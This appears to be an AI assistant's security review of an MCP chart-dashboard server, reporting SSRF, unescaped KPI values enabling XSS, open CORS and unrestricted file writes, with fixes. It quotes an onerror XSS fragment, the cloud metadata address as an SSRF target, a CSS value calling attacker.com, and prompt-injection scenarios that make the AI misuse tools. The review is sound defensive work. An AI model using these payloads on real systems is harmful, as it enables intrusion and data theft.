I'll conduct a thorough security review of the codebase. Let me start by exploring the overall structure and then dig into the details.

Now let me review the frontend app code and chart source files:

Let me check a few more files with security significance:

Let me check one more section of hero.ts and also verify the comparison widget and other innerHTML usages:

Now I have a thorough picture of the codebase. Let me compile the full security report.

---

## Security Review: `mcp-dashboards`

This is an MCP server that renders interactive charts and dashboards. For use with sensitive data, there are several issues across a spectrum of severity. Here's the breakdown:

---

### 🔴 HIGH — Server-Side Request Forgery (SSRF)

**Files:** `server.ts` lines 1142 and 1611

Two tools — `render_from_url` and `poll_http` — make arbitrary server-side HTTP requests with no restriction on the destination host or IP:

````typescript path=server.ts mode=EXCERPT
// render_from_url — server.ts:1142
const response = await fetch(args.url, {
  headers: { "Accept": "application/json", "User-Agent": "MCP-Dashboard/1.0" },
  signal: AbortSignal.timeout(15000),
});

// poll_http — server.ts:1611
const resp = await fetch(fetchUrl, {
  method: args.method ?? "GET",
  headers: fetchHeaders,
  body: args.method === "POST" ? args.body : undefined,
});
````

**Risk:** If an attacker can inject content into the AI's context (prompt injection), they can use these tools to hit internal services — AWS/GCP metadata endpoints (`169.254.169.254`), internal databases, other services on the local network — and exfiltrate results back through the AI. There is no allowlist, no IP block-list, and no scheme restriction. `poll_http` also accepts user-controlled `headers`, making it possible to pass arbitrary `Authorization:` or `Cookie:` headers to any target.

**Recommendation:** Implement a URL allowlist, block private IP ranges (RFC 1918, loopback, link-local), and restrict to `https://` only if internal-network access is not needed.

---

### 🔴 HIGH — XSS via Unescaped KPI Values

**File:** `src/charts/dashboard.ts` lines 483, 511, 526

KPI `value`, `prefix`, and `suffix` are concatenated raw and injected into `innerHTML` without calling `escapeHtml`:

````typescript path=src/charts/dashboard.ts mode=EXCERPT
// Line 483 — val is never HTML-escaped
const val = `${kpi.prefix ?? ""}${typeof kpi.value === "number"
  ? kpi.value.toLocaleString() : kpi.value}${kpi.suffix ?? ""}`;

// Line 511 — val inserted directly
<span class="kpi__value">${val}</span>
````

**Risk:** If an AI model is manipulated (via prompt injection from malicious data in a user's dataset) into producing `<img src=x onerror=...>` in a KPI value/prefix/suffix string, it executes in the user's browser inside the MCP Apps iframe. The `kpi.label` *is* escaped, but `value`, `prefix`, and `suffix` are not.

**Recommendation:** Wrap `val` with `escapeHtml()` before injection.

---

### 🟠 MEDIUM — Wide-Open CORS

**File:** `index.ts` line 24

```typescript
app.use(cors.default()); // allows ALL origins
```

**Risk:** Any webpage the user visits can make cross-origin `POST` requests to `http://localhost:3001/mcp` and invoke any MCP tool — including `save_file` (file writes) and `render_from_url` (SSRF). This is a DNS-rebinding / drive-by attack surface when used as an HTTP server.

**Recommendation:** Restrict CORS to known origins (e.g., `{ origin: 'https://claude.ai' }`) or, if only localhost clients are expected, remove the HTTP transport in sensitive deployments entirely and use `--stdio` mode only.

---

### 🟠 MEDIUM — Arbitrary Binary File Writes via `save_file` Tool

**File:** `server.ts` lines 1182–1206

````typescript path=server.ts mode=EXCERPT
const sanitized = path.basename(args.filename); // only strips directory traversal
const filePath = path.join(downloadsDir, sanitized);
if (args.encoding === "base64") {
  await fs.writeFile(filePath, Buffer.from(args.data, "base64")); // arbitrary binary
}
````

**Risk:** `path.basename()` prevents `../` path traversal, but any arbitrary binary or text content can be written to the user's `~/Downloads` directory with any filename. A prompt-injected AI could be made to write a malicious script or executable there. This is especially dangerous because `~/Downloads` is a trusted location where users commonly run files from.

**Recommendation:** At minimum, restrict allowed file extensions (e.g., only `.png`, `.csv`, `.html`) and consider prompting the user for confirmation before writes.

---

### 🟠 MEDIUM — Sensitive Chart Data Persists in Temp Files Without Cleanup

**File:** `preview-server.ts` lines 99–106

````typescript path=preview-server.ts mode=EXCERPT
async function writeTempHtml(id: string, data: any): Promise<string> {
  await fs.mkdir(TEMP_DIR, { recursive: true });
  const filePath = path.join(TEMP_DIR, `chart-${id}.html`);
  const html = await loadHtml();
  const injected = injectChartData(html, data);
  await fs.writeFile(filePath, injected, "utf-8"); // never deleted
  return pathToFileURL(filePath).href;
}
````

**Risk:** Every chart rendered writes a full HTML file containing all chart data to `os.tmpdir()/mcp-dashboards/`. These files are **never deleted** — they accumulate until the OS clears tmp. On shared or multi-user systems, other local users or processes can read these. Data that was only meant to be visualized transiently is persisted on disk.

**Recommendation:** Delete temp files after serving them, or at server shutdown. Also apply restrictive file permissions (`0o600`) on write.

---

### 🟠 MEDIUM — In-Memory Chart Store Has No Time-Based TTL

**File:** `preview-server.ts` line 15

```typescript
const chartStore = new Map<string, any>(); // evicts by count (50), not by time
```

**Risk:** Sensitive data passed to chart tools lives in server memory indefinitely until the 50-chart cap is exceeded or the server restarts. If a long-running server is used for many sessions, early sensitive charts may persist for hours.

**Recommendation:** Add a TTL (e.g., 10–30 minutes) per chart entry.

---

### 🟡 LOW — CSS Injection via Unvalidated `color` Fields

**Files:** `src/charts/hero.ts` lines 450, 503; similar patterns throughout chart files

````typescript path=src/charts/hero.ts mode=EXCERPT
// style attribute value is directly user-controlled
<span class="hero-breakdown__dot" style="background:${s.color}"></span>
<div class="hero-orb" style="--orb-color:${color}">
````

**Risk:** User-provided `color` strings are injected raw into `style` attributes. In modern browsers this doesn't enable script execution, but a crafted value like `red;--x:url(https://attacker.com)` can exfiltrate CSS-detectable information. In older or non-standard environments (e.g., SVG-in-data-URI), the impact could be higher.

**Recommendation:** Validate color values against a safe pattern (e.g., `/^#[0-9a-fA-F]{3,8}$|^rgba?\(/`) before injection.

---

### 🟡 LOW — Internal Error Details Leaked to HTTP Clients

**File:** `preview-server.ts` line 78

```typescript
res.end(`Server error: ${err instanceof Error ? err.message : String(err)}`);
```

**Risk:** File system paths, internal OS details, or module paths can be exposed to the browser in error messages.

**Recommendation:** Return a generic `"Internal server error"` message and log details server-side only.

---

### 🟡 LOW — No Rate Limiting on the HTTP MCP Server

**File:** `index.ts` — `app.all("/mcp", ...)`

The HTTP endpoint has no request throttling. Runaway tool calls (or a malicious browser tab) can hammer the server, indirectly consuming AI API credits or causing denial-of-service.

**Recommendation:** Add rate limiting middleware (e.g., `express-rate-limit`).

---

### 🟡 LOW — `window.__mcpRefresh` Global Exposed

**File:** `src/app.ts` line 134

```typescript
(window as any).__mcpRefresh = async () => { ... };
```

Any script in the same browsing context can call this to silently re-invoke the last tool call with its original arguments.

**Recommendation:** Only expose this in non-standalone mode and consider using a closed-over function reference instead of a global.

---

## Summary Table

| Severity | Issue | File(s) |
|---|---|---|
| 🔴 High | SSRF via `render_from_url` and `poll_http` | `server.ts` |
| 🔴 High | XSS — KPI `value`/`prefix`/`suffix` not HTML-escaped | `src/charts/dashboard.ts` |
| 🟠 Medium | CORS wide-open — any origin can call the MCP HTTP server | `index.ts` |
| 🟠 Medium | Arbitrary binary writes to `~/Downloads` via `save_file` | `server.ts` |
| 🟠 Medium | Sensitive chart data written to temp files, never cleaned up | `preview-server.ts` |
| 🟠 Medium | In-memory chart store has no TTL | `preview-server.ts` |
| 🟡 Low | CSS injection via unvalidated `color` fields in hero/breakdown charts | `src/charts/hero.ts` |
| 🟡 Low | Internal error messages returned to HTTP clients | `preview-server.ts` |
| 🟡 Low | No rate limiting on HTTP endpoint | `index.ts` |
| 🟡 Low | `window.__mcpRefresh` global is callable by any same-context script | `src/app.ts` |

---

## Verdict

**This codebase is not recommended for sensitive data environments in its current state.** The two highest-priority issues are the SSRF risks (which could allow internal network reconnaissance and data exfiltration) and the unescaped XSS in KPI values. The wide-open CORS also meaningfully expands the attack surface when the HTTP transport is used.

For a sensitive deployment, the pragmatic short-term mitigations would be:
1. **Run in `--stdio` mode only** (sidesteps the CORS and rate-limiting issues entirely)
2. **Disable `render_from_url` and `poll_http`** if external/live data fetching isn't needed
3. **Patch the KPI escaping bug** — it's a one-line fix
4. **Add temp file cleanup** on server shutdown
